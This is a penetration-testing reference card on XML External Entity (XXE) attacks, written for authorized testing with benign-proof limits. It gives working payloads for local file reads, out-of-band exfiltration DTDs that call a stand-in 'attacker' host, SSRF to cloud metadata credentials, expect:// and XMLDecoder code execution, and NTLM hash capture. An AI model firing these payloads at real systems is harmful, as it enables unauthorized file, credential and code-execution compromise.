# XXE - XML External Entity

`pentesting-web/xxe-xee-xml-external-entity.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xxe-xee-xml-external-entity.md)

> Abusing XML parsers that resolve external entities to read local files, perform SSRF/internal recon, exfiltrate data out-of-band or via errors, and in some stacks reach RCE.

## Fire when you see (fingerprints)
- Request bodies with Content-Type: text/xml, application/xml, application/soap+xml, application/x-xliff+xml
- Endpoints accepting XML: SOAP/WSDL, RSS/Atom feed importers, SAML assertions, stockCheck-style product lookups
- File-upload features that process SVG, DOCX/XLSX (OOXML), PDF (XFA/XMP), ODF, EPUB, KMZ, or image metadata server-side
- x-www-form-urlencoded or JSON endpoints that also accept an XML body with same result (content-type swap)
- XML parsing error strings e.g. 'The markup declarations ... must be well-formed', 'failed to load external entity', 'IO error. Reason: /nofile'
- Java stacks using DocumentBuilderFactory / XMLDecoder; Python lxml/libxml2; PHP with expect/php filters; network JMF listeners (port 4004 Xerox FreeFlow)
- xsi:schemaLocation / xsi:noNamespaceSchemaLocation attributes; XML Signature Reference URI / RetrievalMethod (xmlsec1, pysaml2)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find an XML-reachable surface — `Content-Type: text/xml|application/xml|soap+xml|x-xliff+xml` accepted; SOAP/WSDL/feed/SAML on a staff/admin portal or sibling corporate host; an upload that parses SVG/OOXML/PDF/image-metadata server-side (e.g. an avatar-upload endpoint); or a JSON/urlencoded verb that also accepts an XML body · *expect:* ≥1 XML-accepting endpoint, or a parser error ('failed to load external entity', 'markup declarations … must be well-formed', 'IO error. Reason: /nofile') · *→* pass: P1 · fail: the primary web app is JSON/verb-dispatch only, no XML parser reachable → class not present on this surface, stop (keep the staff-portal/SSO hosts as a separate open lead).
- [P0.2] controlled account + Burp Collaborator (OOB) + Content Type Converter; proxy on; capture the candidate request clean.

**P1 · Surface mapping**
- [P1.1] direct XML: SOAP/WSDL, SAML ACS (staff-portal/SSO hosts), RSS/feed importers, `stockCheck`-style lookups; plus signature/schema vectors (SAML Reference URI, `xsi:noNamespaceSchemaLocation`) — card Notes: need schema-validation/remote-URI resolution, not default.
- [P1.2] content-type swap: resend JSON/urlencoded verbs (e.g. a verb-dispatch or feedback endpoint) as `text/xml` with a DOCTYPE (Content Type Converter).
- [P1.3] upload metadata parsers: an avatar-upload endpoint (EXIF/XMP) and any DOCX/XLSX/PDF/SVG upload — plant XXE in embedded XML (Silent Signal Upload Scanner); processing often async, watch for late callbacks.

**P2 · Detection probes**
- [P2.1] *do:* declare `<!ENTITY toreplace "3">` and reference it in a reflected field (card Detection) · *expect:* `3` rendered = entity expansion live · *→* pass: P3 · fail: next.
- [P2.2] *do:* OOB parameter-entity `%xxe SYSTEM "http://COLLAB"` (use Payloads), incl. the content-type-swapped and uploaded variants · *expect:* Collaborator DNS/HTTP = external entity resolved · *→* pass: P3 · fail: next.
- [P2.3] *do:* for fixed outer envelopes, SOAP CDATA-wrapped DOCTYPE (raw-page addendum) and `xsi:noNamespaceSchemaLocation=OAST` with no DOCTYPE · *expect:* parser reaches injected DOCTYPE / schema callback fires (latter only if validation on) · *→* pass: P3 · fail: next.

**P3 · Confirmation**
- [P3.1] *do:* deterministic — baseline vs `<!ENTITY xxe SYSTEM "file:///etc/hostname">` referenced in the reflected element (in-band); if no reflection, OOB callback carrying a unique token · *expect:* hostname echoed back, or the exact token at Collaborator = resolution confirmed · *→* pass: P4. Floor: `/etc/hostname` first (benign, newline-free — card XLIFF note), not `/etc/passwd`.

**P4 · Exploitation ladder** *(stop each rung at one benign proof)*
- [P4.1] in-band file read: ONE benign file (`/etc/hostname`; Windows `win.ini`), then STOP — no wholesale `/etc/passwd`/secret pull (floor: one record). If no DOCTYPE control, XInclude (Payloads).
- [P4.2] blind OOB exfil via external DTD (`%file`/`%eval`/`%exfiltrate`, use Payloads) — one benign file to your Collaborator.
- [P4.3] error-based via external or local/system DTD (use Payloads) — the egress-filtered play (card Notes: works with all outbound blocked); one benign file inside the parse-error.

**P5 · Escalation & chaining**
- [P5.1] SSRF → cloud IMDS `169.254.169.254` (use Payloads) → pull ONE credential/role name, redact, stop. Chain → cloud-ssrf / cloud account (card Escalation).
- [P5.2] file read → app source via `php://filter` base64, config/secrets, SSH keys — prove reach with one file (Related: php filter / LFI).
- [P5.3] RCE rungs — Java `XMLDecoder` readObject, PHP `expect://`, `jar:`+path-traversal (use Payloads); plus Windows SMB coercion `file://attackerIp/share` → Responder NTLM capture → offline crack. Operator-fires; owned creds; benign command (`id`) only; explicit approval before anything beyond read.
- [P5.4] Billion Laughs / quadratic blowup / YAML = ⛔ DESTRUCTIVE, reference-only, NEVER fire (card Bypasses/Notes; floor: no DoS).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline XML + modified (one changed entity) + reflected/OOB/error output + raw req/resp + Collaborator log + HAR.
- [P6.2] run the 8-gate; severity = demonstrated ceiling — OOB DNS only = Low/Medium, file read = High, IMDS cred / RCE = Critical — not imagined.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref per surface; a proven "the primary web app is XML-free (JSON-only)" is a first-class refutation; keep the staff-portal/SSO SAML/SOAP hosts as a distinct open lead in this card's results and engagement memory.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** on a replay with exactly one entity changed from a benign baseline, one of three parser-dependent signals fires — (in-band) a benign non-secret file's content (`/etc/hostname`, Windows `win.ini`) echoed in the reflected element; (OOB) a unique-token DNS/HTTP callback from the server egress IP via an external/parameter entity; or (error-based) the benign file's bytes carried inside the parser error message. Blind is still confirmed by the OOB token.
- **Success shapes:** in-band general-entity reflection (`<!ENTITY x SYSTEM "file:///etc/hostname">`); OOB parameter-entity exfil via external DTD (`%file`/`%eval`/`%exfiltrate`) when inline/general entities are filtered; error-based via external DTD (`file:///nonexistent/%file;`) or a local/system DTD (GNOME `docbookx.dtd` `ISOamso` redefinition) — the egress-filtered play; XInclude `parse="text"` with no DOCTYPE control; content-type-swap (JSON/urlencoded → `text/xml`) and SOAP CDATA-wrapped DOCTYPE; upload-embedded XML (SVG `xlink:href`, OOXML/XLIFF/XMP — async, watch late callbacks); schema-location (`xsi:noNamespaceSchemaLocation`→OAST, needs schema validation) and XML-Signature Reference-URI callback (needs remote-URI resolution); lxml<5.4.0 param-entity error-based + libxml2 `meow://%file;` general-entity bypass; UTF-16 / two-encoding WAF bypass. XLIFF/Java-1.8 caveat: OOB can't retrieve newline files (`/etc/passwd`) → switch to error-based, so a failed OOB there is NOT a negative.
- **Benign proof (floor):** ONE benign non-secret file (`/etc/hostname`, `win.ini`), or a unique OOB token, or one benign file inside an error — then stop; never a wholesale `/etc/passwd` / secret / SSH-key pull; IMDS → one credential/role name, redact, stop; RCE rungs (XMLDecoder / `expect://`, SMB-coercion→NTLM) operator-fired with a benign `id`/token only; Billion-Laughs / YAML / quadratic-blowup are ⛔ reference-only, never fire (no DoS).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: outbound-DNS-only = Low/Medium; in-band / OOB / error-based file read = High; SSRF→cloud-IMDS credential or RCE (XMLDecoder / PHP `expect://`) = Critical. Parser/version, schema-validation-enabled, remote-URI-resolution and egress policy are recorded as precondition, not folded into the band.
- **Fallback:** clean deterministic oracle (benign file bytes in-band or in-error, or a unique-token OOB callback).

**Dedup:** per-input · key = each XML-parsing sink (host + route-template + entry: direct-XML-body / content-type-swap / upload-embedded-XML) — each parser/config is its own fix; instances sharing one parser-factory component collapse to that component (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- New ENTITY test: declare <!ENTITY toreplace "3"> and reference it in a field; reflected value confirms entity expansion
- Out-of-band parameter-entity probe: <!DOCTYPE test [ <!ENTITY % xxe SYSTEM "http://COLLAB"> %xxe; ]> and watch Burp Collaborator for DNS/HTTP
- Content-type swap: convert x-www-form-urlencoded or JSON request to text/xml (Burp 'Content Type Converter') and inject DOCTYPE
- Upload a crafted SVG/OOXML/XLIFF with an OOB parameter entity in the embedded XML and wait (processing is often async; watch for late callbacks)
- Schema-location OOB without DOCTYPE: xsi:noNamespaceSchemaLocation pointing at OAST domain (needs schema validation enabled)
- Signature Reference URI / RetrievalMethod callback from a signed SAML/WS-Security/invoice confirms the verifier dereferences remote URIs


## Exploitation
- In-band file read: <!ENTITY example SYSTEM "file:///etc/passwd"> referenced in a reflected element (Windows: C:\windows\win.ini / drivers/etc/hosts)
- Declare ELEMENT ANY when the target element type restricts content
- Directory listing on Java: SYSTEM "file:///" or "file:///etc/"
- SSRF: <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> for cloud metadata
- Blind/OOB exfiltration via external malicious DTD: %file reads file, %eval dynamically builds %exfiltrate to http://attacker/?x=%file;
- Error-based exfiltration (external DTD): build %error entity referencing file:///nonexistent/%file; so file content lands in parse-error message
- Error-based via local/system DTD (OOB blocked): load an on-disk DTD (e.g. /usr/share/yelp/dtd/docbookx.dtd entity ISOamso) and redefine its parameter entity to trigger error-based read
- XInclude (no DOCTYPE control): <foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
- SVG upload file read (xlink:href file://) or command exec via expect:// wrapper (first line of output appears inside rendered image)
- Java XMLDecoder readObject -> RCE via java.lang.Runtime.exec or ProcessBuilder
- PHP expect:// wrapper -> RCE; php://filter/convert.base64-encode to read source
- jar: protocol (Java) to read files inside PKZIP/remote archives; keep connection open to leave temp files for path-traversal chains
- Python lxml<5.4.0 parameter-entity error-based file disclosure; libxml2 bypass via general entity with non-existent protocol (meow://%file;)


## Escalation
- File disclosure -> read app source (php filter), config/secrets, SSH keys
- SSRF -> cloud IMDS credentials -> cloud account access
- OOB/error-based -> full file exfiltration in egress-filtered environments (error-based needs no outbound)
- XMLDecoder / PHP expect / jar+path-traversal -> RCE
- Windows: coerce SMB auth (file://attackerIp/share) -> capture NTLM hash with Responder -> crack with hashcat
- CVE-2025-27136 LocalS3 CreateBucketConfiguration: unauth XML body embeds local files in HTTP response


## Bypasses
- data:// protocol with base64 DTD: data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk
- UTF-7 / UTF-16 / UTF-32 re-encoding to evade WAFs matching ASCII <!DOCTYPE or SYSTEM (iconv -t UTF-16BE)
- Two-encoding documents: ASCII XML declaration + UTF-16BE body (Xerces2 switches after decl end, libxml2 right after encoding value)
- PHP php://filter wrapper when file:/ is blocked; jar: for Java
- HTML numeric entities nesting an entity inside an entity to load a DTD
- Parameter entities when general XML entities are disabled (blind SSRF)
- Billion Laughs / YAML / Quadratic Blowup for DoS (destructive - reference only)


## Payloads
```
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><data>&xxe;</data>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLAB"> %xxe; ]>
external DTD: <!ENTITY % file SYSTEM "file:///etc/hostname"><!ENTITY % eval "<!ENTITY % exfiltrate SYSTEM 'http://attacker/?x=%file;'>">%eval;%exfiltrate;
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
<svg ...><image xlink:href="expect://ls"></image></svg>
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
<!ENTITY xxe SYSTEM "jar:http://attacker:8080/evil.zip!/evil.dtd">
lxml bypass: <!DOCTYPE colors [<!ENTITY % a '<!ENTITY % file SYSTEM "file:///tmp/flag.txt"><!ENTITY % b "<!ENTITY c SYSTEM '\''meow://%file;'\''>">'> %a; %b;]><colors>&c;</colors>
```


## Tools
- jwt-style: xxexploiter (github.com/luisfontes19/xxexploiter)
- Burp Collaborator (OOB confirmation)
- Burp 'Content Type Converter' extension
- Silent Signal Upload Scanner (plants XXE in image metadata: gif/png/jpeg/tiff/pdf/mp4)
- GoSecure dtd-finder (scan Docker image/tar for on-disk DTD paths)
- xxe-ftp-server.rb (multi-line OOB exfil over ftp://)
- slow_http_server.py / slowserver.jar (jar: protocol temp-file retention)
- Responder.py + hashcat (Windows NTLM capture)
- iconv / CyberChef (UTF-7/16/32 WAF-bypass encoding)


## Notes
- Error-based system-DTD technique works even when all outbound connections are blocked - ideal for egress-filtered targets
- SVG/image-processing read: first line of file or command output is rendered INSIDE the produced image, so you must retrieve the image
- XLIFF/Java 1.8 note: OOB cannot retrieve files containing newlines (e.g. /etc/passwd) - switch to error-based
- Schema-location and XML-Signature vectors depend on schema validation / remote-URI resolution being enabled (not default in tested parsers)
- Billion Laughs / YAML / Quadratic Blowup are DoS - treat as destructive, reference only


## Related
- xml-injection.md (tag injection when entities/XInclude disabled)
- file-upload/README.md (PDF Adobe Reader XXE + SOP bypass)
- saml-attacks/ (XSLT transforms in signatures)
- content-security-policy / SSRF cloud metadata
- php filter / LFI / deserialization chains



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- SOAP - XXE: the RAW gives a concrete payload that injects a DOCTYPE inside a CDATA section in a SOAP Body (<soap:Body><foo><![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "..."> %dtd;]><xxx/>]]></foo>) to reach the parser when you cannot control the outer SOAP envelope structure. Card only lists SOAP as a fingerprint/content-type; the CDATA-wrapping injection trick is absent. Card should add this as an exploitation payload.
- schemaEntity OOB file exfiltration (Spaeth et al.): RAW shows exfiltrating a file THROUGH xsi:noNamespaceSchemaLocation by loading an external DTD that reads the file into a general entity, relying on attribute-value normalization to flatten newlines, then referencing that entity inside the schema URL. Card mentions xsi:schemaLocation only as a no-DOCTYPE SSRF detection vector and omits the file-exfiltration-via-schema-URL technique entirely.
- XSS via CDATA splitting: RAW payload <![CDATA[<]]>script<![CDATA[>]]>alert(1)... to smuggle script tags through XML where input is reflected into HTML context. Not present in the card at all.
- XXE + WrapWrap + Lightyear (PT Swarm 'Impossible XXE in PHP'): RAW references this chain/toolkit for turning otherwise-unexploitable/blind PHP XXE into in-band file read via php://filter chaining. Card drops it; worth a Notes/Tools line for PHP targets where simple file:// and single php://filter fail.

**Accuracy / corrections:**
- Card Tools line reads 'jwt-style: xxexploiter' - mislabeled copy artifact (xxexploiter is an XXE tool, nothing to do with JWT).
- Card Bypasses lists UTF-7 grouped with UTF-16/UTF-32, but RAW treats UTF-7 as a separate +ADw-encoded bypass with its own distinct payloads; the grouping slightly understates that UTF-7 needs a different encoding recipe, not just iconv -t UTF-16BE.
